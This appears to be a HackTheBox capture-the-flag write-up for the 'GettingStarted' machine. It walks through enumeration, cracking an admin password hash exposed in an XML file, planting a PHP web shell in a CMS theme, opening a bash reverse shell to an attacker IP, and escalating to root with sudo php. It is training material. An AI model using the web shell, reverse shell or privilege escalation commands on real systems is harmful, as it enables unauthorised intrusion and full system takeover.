# HTB GettingStarted Writeup

Hello everybody! Come join me on my journey through HackTheBox's Penetration Tester path (CPTS).
We approach this machine as a black box, since we don't have any information about it except for the IP address.

## User.txt:

### Enumeration

We first start with an Nmap scan so that we can see all the open ports. I also like adding flags like:

1. **-sS:**  *SYN scan also known as a stealth scan*

2. **-sV:**  *what service and version are running on that port*

3. **-v:**  *shows additional information during the scan*

4. **-oA:**  *outputting the results to txt, greppable, xml*

![](assets/nmap.png)

Then we go to the web server that is running on port 80.

![](assets/webserver.png)

We look at the site's page source to see whether there's any hidden information, and to our luck we encounter a domain name  "gettingstarted.htb".

![](assets/domain.png)

We then add it to /etc/hosts, which might cause the web server to load a different page.

![](assets/hosts.png)

We now see that it loads the same page but properly and does not load any additional information.

![](assets/web.png)

OK, let's run Gobuster and find hidden dirs. The additional flags I use are:

1. **-x:**  *which adds custom suffixes*

2. **-o:**  *that outputs the results to a file*

As you can see, I regularly output scans to a file. The act of documenting scans is a habit that is beneficial for you as a penetration tester. 

![](assets/gobuster.png)

Nice, we have several interesting directories. Let's start with the obvious /admin/. This is an admin login page, but what could be the credentials?

![](assets/admin.png)

After some digging I found this  http://gettingstarted.htb/data/users/admin.xml . Seems like we have a username "admin" and the hash d033e22ae348aeb5660fc2140aec35850c4da997 let's crack it.

![](assets/admin_xml.png)

First we identify it:

![](assets/hash.png)

So now that we know it's SHA1 we can input that information into John with the hash itself. 

![](assets/sha1.png)

Hooray! We have a password, let's log in.

### foothold

Seems like we've stumbled upon a CMS admin panel. We want to check whether file upload is possible. So, after a search I found no available ways of uploading  files via the admin panel yet it is possible to edit the themes.

![](assets/theme.png)

Then delete the page and add 

```php
<?php system($_GET['cmd']); ?>
```

![](assets/exploitation.png)

We save the changes and go to the url above.

![](assets/success.png)

Success! We are able to execute code on the server, let's open a listener and start a reverse shell. We URL encode the payload so it passes to the server correctly.

```bash
bash -c '/bin/bash -i >& /dev/tcp/10.10.14.63/4444 0>&1'
```

Aaaand a shell! Let's print user.txt .

![](assets/foothold.png)

![](assets/user.png)

## 

## Root.txt:

### Privilege Escalation

Now we have a shell, let's try to elevate our privileges starting with the classic

```bash
sudo -l
```

![](assets/sudo.png)

Excellent, we can run PHP as root without a password, let's go to GTFOBins

![](assets/gftobins.png)

```bash
sudo php -r "system('/bin/bash');"
```

Yes, we are root! We can print root.txt .

![](assets/rootshell.png)
